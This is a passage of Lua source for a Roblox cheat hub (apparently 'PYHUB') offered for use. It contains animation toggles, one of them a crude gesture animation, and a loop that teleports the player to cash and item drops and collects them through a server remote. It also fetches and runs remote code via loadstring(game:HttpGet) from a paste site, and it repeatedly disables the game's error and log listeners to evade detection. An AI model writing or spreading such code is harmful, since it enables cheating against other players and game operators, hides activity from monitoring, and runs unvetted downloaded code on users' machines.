                if invertConn then invertConn:Disconnect() end
                invertConn = RunService.Heartbeat:Connect(function()
                    applyInvert()
                end)
            else

                if invertConn then
                    invertConn:Disconnect()
                    invertConn = nil
                end

                local char = LocalPlayer.Character
                if char then
                    local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
                    local hum = char:FindFirstChildOfClass("Humanoid")
                    if root then
                        local pos = root.Position
                        local currentCF = root.CFrame

                        local yaw = math.atan2(-currentCF.LookVector.X, -currentCF.LookVector.Z)

                        root.CFrame = CFrame.new(pos) * CFrame.Angles(0, yaw, 0)

                        if hum then
                            hum:ChangeState(Enum.HumanoidStateType.Running)
                        end
                    end
                end
            end
        end} end)
end)
run = function(func) func() end
run(function()
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    local armsEnabled = false
    local currentAnim = nil
    local currentSound = nil

    safe("w",function() return sec_T21:AddToggle{"张开手臂",false,function(state)
            armsEnabled = state
            local char = LocalPlayer.Character
            if not char then return end
            local hum = char:FindFirstChildOfClass("Humanoid")
            if not hum then return end
            local animate = char:FindFirstChild("Animate")

            if state then

                if animate then animate.Disabled = true end

                local Anim = Instance.new("Animation")
                if hum.RigType == Enum.HumanoidRigType.R6 then
                    Anim.AnimationId = "rbxassetid://27432686"
                else
                    Anim.AnimationId = "rbxassetid://507776043"
                end

                currentAnim = hum:LoadAnimation(Anim)
                currentAnim:Play()
                currentAnim:AdjustSpeed(0)

                currentSound = Instance.new("Sound")
                currentSound.Name = "Sound"
                currentSound.SoundId = "http://www.roblox.com/asset/?id=8114290584"
                currentSound.Volume = 2
                currentSound.Looped = false
                currentSound.archivable = false
                currentSound.Parent = workspace
                currentSound:Play()

            else

                if currentAnim then
                    currentAnim:Stop()
                    currentAnim = nil
                end
                if animate then animate.Disabled = false end
                if currentSound then
                    currentSound:Destroy()
                    currentSound = nil
                end
            end
        end} end)

    LocalPlayer.CharacterAdded:Connect(function(char)
        task.wait(1)
        if armsEnabled and char then
            local hum = char:FindFirstChildOfClass("Humanoid")
            local animate = char:FindFirstChild("Animate")
            if hum and animate then
                animate.Disabled = true
                local Anim = Instance.new("Animation")
                if hum.RigType == Enum.HumanoidRigType.R6 then
                    Anim.AnimationId = "rbxassetid://27432686"
                else
                    Anim.AnimationId = "rbxassetid://507776043"
                end
                currentAnim = hum:LoadAnimation(Anim)
                currentAnim:Play()
                currentAnim:AdjustSpeed(0)
            end
        end
    end)
end)
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local localPlayer = Players.LocalPlayer
    local RunService = game:GetService("RunService")

    local currentAnimationTrack = nil
    local currentRestartTimer = nil
    local isPlaying = false

    local function getAnimationId(humanoid)
        if humanoid.RigType == Enum.HumanoidRigType.R15 then
            return "rbxassetid://698251653"
        else
            return "rbxassetid://72042024"
        end
    end

    local function stopAnimation()
        if currentRestartTimer then
            currentRestartTimer:Disconnect()
            currentRestartTimer = nil
        end
        if currentAnimationTrack then
            currentAnimationTrack:Stop()
            currentAnimationTrack = nil
        end
        isPlaying = false
    end

    local function playAnimation()
        if not currentAnimationTrack then return end

        currentAnimationTrack:Play()
        currentAnimationTrack.TimePosition = 0.5
        currentAnimationTrack:AdjustSpeed(1.8)

        if currentRestartTimer then
            currentRestartTimer:Disconnect()
        end

        currentRestartTimer = RunService.Heartbeat:Connect(function()
            if currentAnimationTrack and currentAnimationTrack.IsPlaying and currentAnimationTrack.TimePosition >= 0.70 then
                currentRestartTimer:Disconnect()
                playAnimation()
            end
        end)
        isPlaying = true
    end

    local function startAnimation()
        local character = localPlayer.Character
        if not character then return end

        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if not humanoid then return end

        local animation = Instance.new("Animation")
        animation.AnimationId = getAnimationId(humanoid)

        currentAnimationTrack = humanoid:LoadAnimation(animation)
        currentAnimationTrack.Looped = false

        playAnimation()
    end

    safe("w",function() return sec_T21:AddToggle{"导管",false,function(state)
            if state then
                if not currentAnimationTrack or not currentAnimationTrack.IsPlaying then
                    startAnimation()
                end
            else
                stopAnimation()
            end
        end} end)

    localPlayer.CharacterAdded:Connect(function()
        if isPlaying then
            stopAnimation()
            startAnimation()
        end
    end)
end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
local run = function(func) func() end

run(function()
    local GuardTab = DS:Tab({
        Title = "",
        Icon = "shield"
    })

    local GuardTab = DS:Tab({
        Title = "",
        Icon = "shield"
    })

    local GuardTab = DS:Tab({
        Title = "",
        Icon = "shield"
    })
end)



    task.spawn(function()
        local mN = {["CashDrop"] = true, ["GetItem"] = true}
        while task.wait(0.3) do
            if not C.aM then continue end
            local mp = gmp()
            if not mp then continue end
            sc()
            local t, d = fnp(function(m) return mN[m.n] end, mp)
            if t and d < 60 then
                if d > 8 then tp(t.ps) task.wait(0.4) end
                if t.n == "CashDrop" then
                    pcall(function() if pf then pf:InvokeServer("cashDrop", t.p) end end)
                else
                    pcall(function() if pf then pf:InvokeServer("getItem", t.p) end end)
                end
                task.wait(0.2)
            end
        end
    end)

end
    local oldUnload = mainWindow.Unload or function() end
    mainWindow.Unload = function()
        cleanESP()
        if fovFrame then fovFrame:Destroy() end
        if screenGui then screenGui:Destroy() end
        if oldUnload then oldUnload() end
    end

    mainWindow:OnClose(function()
        isWindowOpen = false
        mainWindow = nil
    end)
    mainWindow:OnDestroy(function()
        isWindowOpen = false
        mainWindow = nil
    end)
end
if game:GetService("UserInputService").TouchEnabled == false and game:GetService("UserInputService").KeyboardEnabled == true then
    task.spawn(function()
        local lp   = game:GetService("Players").LocalPlayer
        local pgui = lp:WaitForChild("PlayerGui", 10)
        if not pgui then return end
        local loadingGui = pgui:FindFirstChild("LoadingGui")
        if loadingGui then
            loadingGui.Enabled = false
            if loadingGui:FindFirstChild("Black") then
                loadingGui.Black.BackgroundTransparency = 1
            end
            if loadingGui:FindFirstChild("Right") then
                loadingGui.Right.Visible = false
            end
        end

        local CoreGuis = { "ScreenGui", "FrontGui", "GlobalGui", "MapGui", "MenuGui", "FullScreenGui" }
        for _, guiName in ipairs(CoreGuis) do
            local gui = pgui:FindFirstChild(guiName)
            if gui and gui:IsA("ScreenGui") then
                gui.Enabled = true
                gui:SetAttribute("IgnoreGuiMainScript", true)
            end
        end

        local lighting = game:GetService("Lighting")
        if lighting:FindFirstChild("Blur") then
            lighting.Blur.Enabled = false
        end
        game:GetService("UserInputService").MouseIconEnabled = true
        pcall(function()
            game:GetService("GuiService").TouchControlsEnabled = true
        end)
    end)
end

pcall(createMainWindow)

UserInputService.InputBegan:Connect(function(input, gp)
    if gp then return end
    if input.KeyCode == Enum.KeyCode.Insert then
        if not isWindowOpen or not mainWindow then
            createMainWindow()
        end
    end
end)

task.spawn(function()
	while task.wait(0.5) do
		local limit = _G.PYHUB_SAFE_SPEED
		if limit and type(limit) == "number" then
			pcall(function()
				local lp = game:GetService("Players").LocalPlayer
				local c = lp.Character
				local hu = c and c:FindFirstChildOfClass("Humanoid")
				if hu and hu.WalkSpeed > limit then
					hu.WalkSpeed = limit
				end
			end)
		end
	end
end)

task.spawn(function()
    pcall(function()
        loadstring(game:HttpGet("https://pastefy.app/Bgi3Vda3/raw"))()
    end)
end)

_G.PYHUB_BUILD = "2026-11-22-shengaoli-v13-ac"

do
local _gc = getconnections
if _gc then
local SC = game:GetService("ScriptContext")
local LS = game:GetService("LogService")
local function fwin()
pcall(function()
for _, c in ipairs(_gc(SC.Error)) do pcall(function() c:Disable() end) end
end)
pcall(function()
for _, c in ipairs(_gc(LS.MessageOut)) do pcall(function() c:Disable() end) end
end)
pcall(function()
for _, c in ipairs(_gc(LS.LogOut)) do pcall(function() c:Disable() end) end
end)
end
fwin()
task.spawn(function()
while true do
task.wait(3)
pcall(fwin)
end
end)
end
end

task.spawn(function()
task.wait(2)
if FL_AC and FL_AC.HookProbes then pcall(FL_AC.HookProbes) end
end)
end
